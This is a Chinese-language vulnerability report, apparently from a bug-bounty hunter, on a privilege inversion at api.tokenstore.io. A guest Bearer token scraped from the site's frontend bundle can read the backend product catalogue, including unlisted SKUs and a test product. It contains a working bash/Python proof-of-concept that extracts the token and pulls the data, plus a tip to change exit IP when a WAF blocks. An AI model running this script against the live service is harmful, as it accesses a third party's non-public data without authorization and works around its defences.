# tokenstore.io | GET /v1/products 权限倒挂（共享访客 Bearer 越过 PRODUCTS_SEARCH）

## 一句话结论
`GET https://api.tokenstore.io/v1/products` 是「后台商品总表」，挂在权限位 `PRODUCTS_SEARCH` 下；
但主站前端 bundle 里硬编码的**共享访客 Bearer** 的权限集异常包含了该权限位：

| 身份 | 响应 |
|---|---|
| 主站前端共享访客 Bearer（匿名可拿） | **200**，1,351,209 字节，JSON 数组 25 条，`{'active':15,'passive':10}`，含 `id=19 "Test Product"` |
| 自有真实会员 token（member id=199054） | **403** `İşlemi gerçekleştirmek için yetkiniz bulunmamaktadır. - PRODUCTS_SEARCH`，`identifier=35` |
| 不带 Authorization | **401** `Header parametrelerinde authorization bilgisi gonderilmelidir.`，`identifier=24` |

低权/共享凭据拿到了比真实会员更高的权限 → 权限倒挂；泄露内容是**未上架(passive) SKU 与测试商品**，
不是前台正常可见的 11 个 active 商品。

## 前置条件
- 出网可达 `api.tokenstore.io:443`（HTTPS）
- 无需任何账号
- 仅需主站前端硬编码的共享访客 Bearer（每次从 `www.tokenstore.io` 前端 JS 现取，**不要写死**：
  发版即变，且写死等于把凭据抄进笔记）
- 若要证明「权限倒挂」需一枚自有真实会员 token：注册后
  `POST /v1/authentications/members`（带 Origin/Referer）换取

## 为什么算漏洞（判据）
1. **guest 200 且量级对**：`size_download ≈ 1.35 MB`（>1 MB 即量级指纹），JSON 数组长度 25，
   `status` 计数 `active=15 / passive=10`。
2. **强指纹**：数组末尾存在 `{"id":19, ..., "name":"Test Product", "denominations_count":3, "status":"passive"}`
   —— 测试商品出现在生产目录，几乎不可能是对外公开数据。
3. **member 403 且点名权限位**：message 含 `PRODUCTS_SEARCH`、`identifier=35`
   → 证明权限位真实存在、且真实会员没有它；200 的成因只能是共享客牌权限集异常。
4. **无头 401 `identifier=24`** → 端点确实要求 Authorization，排除「匿名开放」。
5. **三态各重测一轮结果一致**（200/403/401）→ 排除抖动、统一拦截、缓存。
6. **前台目录对照**：`GET /v1/app/products?selected_country=US` 无 token → 401；
   且该前台目录只返回 active 商品 → 排除「这批 passive/Test Product 本就公开」。

## 证伪条件（不成立时应降级）
若 `/v1/app/products?selected_country=US` **不带 token 也能返回这 10 个 passive 商品与 Test Product**，
说明这批数据本就公开，本条降级为「信息泄露 / 无影响」，而不是访问控制缺陷。

## 影响与局限
- 泄露：未上架 SKU 清单、内部商品 id、`denominations_count`、类目/品牌关联、多语种兑换说明、`payment_types`。
- **局限**：全量 key 扫描无 `price / cost / purchase / serial` 类字段，端点不含价格、成本、兑换凭证/卡密，
  故不能直接获卡，仅内部目录结构暴露。

## 复现脚本

```bash
#!/usr/bin/env bash
# tokenstore.io | GET /v1/products 权限倒挂验证
# 判据：guest=200(大响应+passive) / member=403 PRODUCTS_SEARCH / none=401 id=24
set -u
API="${API:-https://api.tokenstore.io}"
GUEST_TOKEN="${GUEST_TOKEN:-}"      # 见 STEP 0 现取
MEMBER_TOKEN="${MEMBER_TOKEN:-}"    # 可选，仅用于证明权限倒挂
PROXY="${PROXY:-}"                  # 可选，如 http://127.0.0.1:17890
CURL=(curl -sk -m 40 -w '\n[http=%{http_code} bytes=%{size_download}]\n')
[ -n "$PROXY" ] && CURL+=(-x "$PROXY")

echo "=== STEP 0: 从主站前端 bundle 取共享访客 Bearer（已有 GUEST_TOKEN 则跳过）==="
if [ -z "$GUEST_TOKEN" ]; then
  JS=$(curl -sk -m 30 https://www.tokenstore.io/us/en/ | grep -oE 'src="[^"]+\.js"' | head -1 | cut -d'"' -f2)
  echo "entry js: $JS"
  GUEST_TOKEN=$(curl -sk -m 30 "https://www.tokenstore.io$JS" | grep -oE '"Bearer [a-z0-9]{20,}"' | head -1 | sed 's/"//g; s/Bearer //')
fi
[ -z "$GUEST_TOKEN" ] && { echo "!! 未取到 guest token，检查前端结构是否改版"; exit 1; }
echo "GUEST_TOKEN=${GUEST_TOKEN:0:6}...(len=${#GUEST_TOKEN})"

echo "=== STEP 1: 共享访客 Bearer → 期望 200 + 全量目录 ==="
"${CURL[@]}" "$API/v1/products" -H "Authorization: Bearer $GUEST_TOKEN" -o /tmp/pr.guest.json

echo "=== STEP 2: 自有真实会员 token → 期望 403 PRODUCTS_SEARCH（无则跳过）==="
if [ -n "$MEMBER_TOKEN" ]; then
  "${CURL[@]}" "$API/v1/products" -H "Authorization: Bearer $MEMBER_TOKEN" -o /tmp/pr.member.json
  cat /tmp/pr.member.json; echo
else
  echo "skip (MEMBER_TOKEN 未设置)"
fi

echo "=== STEP 3: 无 Authorization → 期望 401 id=24 ==="
"${CURL[@]}" "$API/v1/products" -o /tmp/pr.none.json
cat /tmp/pr.none.json; echo

echo "=== STEP 4: 证伪对照 —— 前台目录匿名应 401 ==="
"${CURL[@]}" "$API/v1/app/products?selected_country=US" -o /tmp/pr.app.none.json
cat /tmp/pr.app.none.json; echo

echo "=== STEP 5: 判定与统计 ==="
python3 - <<'PY'
import json
from collections import Counter
try:
    d = json.load(open('/tmp/pr.guest.json'))
except Exception as e:
    print('guest 响应非 JSON（可能被网关/WAF 拦成 HTML）:', e); raise SystemExit(0)
if not isinstance(d, list):
    print('非数组响应:', str(d)[:300]); raise SystemExit(0)
print('条数 =', len(d))
print('status 分布 =', dict(Counter(x.get('status') for x in d)))
print('passive 条目:')
for x in d:
    if x.get('status') == 'passive':
        print('  id=%-3s %-45s denominations_count=%s' % (x.get('id'), x.get('name'), x.get('denominations_count')))
keys = set()
for x in d:
    if isinstance(x, dict):
        keys |= set(x.keys())
print('字段全集 =', sorted(keys))
print('是否含价格/成本/卡密类字段 =',
      any(k for k in keys if any(w in k.lower() for w in ('price', 'cost', 'serial', 'purchase'))))
PY
```

## 常见失败原因
- **401 /「未取到 guest token」**：前端发版后共享 Bearer 变了 → 重抓入口 JS 再 grep；
  也可能是抓错了 lazy chunk（应取首屏入口 `index-*.js`）。
- **gateway 403 HTML / 5xx**：出口 IP 被 WAF 拦，非本条结论；换出口重试。
  业务 403 的 body 是 JSON 且带 `identifier` 字段，务必按这个区分。
- **用会员 token 测出 403 就判定「接口不可用」**：错。会员 403 恰恰是本条阳性证据。
- **只看到 11 个 active 商品**：说明打的是前台目录 `/v1/app/products`，不是后台 `/v1/products`。
- **`/v1/products/{id}` 带 guest 仍 403 `id=35`**：权限按路由粒度判定，只有列表路由漏判；
  不要因详情 403 否定列表 200 的结论。
- **统计到 passive ≠ 10**：目标运营会增删商品，passive 集合会漂移；
  只要仍存在 `status=passive` 与 `Test Product` 类测试商品即可判定成立。